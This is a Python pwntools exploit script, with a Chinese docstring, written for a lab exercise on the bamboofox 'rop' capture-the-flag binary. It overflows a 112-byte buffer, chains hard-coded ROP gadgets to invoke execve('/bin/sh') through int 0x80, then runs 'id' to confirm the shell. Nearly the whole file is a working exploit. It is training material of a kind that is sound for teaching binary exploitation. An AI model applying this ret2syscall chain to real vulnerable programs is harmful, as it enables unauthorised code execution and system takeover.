#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验2A-3 ret2syscall（bamboofox rop）
思路：静态链接、开 NX。无 system，但 .data 中有 "/bin/sh"(0x80be408)。
     直接构造 execve("/bin/sh",0,0) 系统调用：
       eax=0xb, ebx=addr("/bin/sh"), ecx=0, edx=0, int 0x80
     用 ROPgadget 找到 pop eax;ret / pop edx;pop ecx;pop ebx;ret / int 0x80，
     溢出后依次布置 gadget 与参数。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './rop'
io = process(BIN)

offset      = 112
pop_eax_ret = 0x080bb196
pop_edx_ecx_ebx_ret = 0x0806eb90
int_0x80    = 0x08049421
binsh       = 0x080be408

io.recvuntil(b'What do you plan to do?\n')
payload = flat([
    b'A' * offset,
    pop_eax_ret, 0xb,
    pop_edx_ecx_ebx_ret, 0, 0, binsh,
    int_0x80,
])
io.sendline(payload)

io.sendline(b'echo RET2SYSCALL_PWNED; id')
_out = io.recvuntil(b'groups', timeout=5)
try:
    _out += io.recv(timeout=0.5)
except Exception:
    pass
import sys as _s; _s.stdout.write(_out.decode('utf-8','replace')); _s.stdout.flush()
log.success('ret2syscall: shell obtained!')
io.sendline(b'exit')
io.wait()